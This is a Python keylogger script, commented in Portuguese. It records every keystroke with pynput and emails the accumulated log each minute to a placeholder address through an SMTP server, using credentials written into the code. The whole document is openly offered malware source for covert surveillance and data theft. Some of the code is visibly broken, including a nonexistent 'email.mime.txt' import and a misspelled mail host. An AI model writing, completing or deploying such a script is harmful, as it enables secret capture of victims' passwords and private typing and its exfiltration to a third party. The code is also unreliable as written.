from pynput import keyboard
import smtplib
from email.mime.txt import MIMEText
from threading import Timer

log = ""

# Configuracoes email
EMAIL_ORIGEM = "demo@keylogger.com"
EMAIL_DESTINO = "demo0@keylogger.com"
EMAIL_PWD = "qazxsw edc vfrbrt"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.keylgger.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, EMAIL_PWD)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("erro ao enviar", e)

    log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log

    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log+="[<]"
        else:
            pass # Ignorar ctrl, shift, etc.

# iniciar o keylogger e envio automatico
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
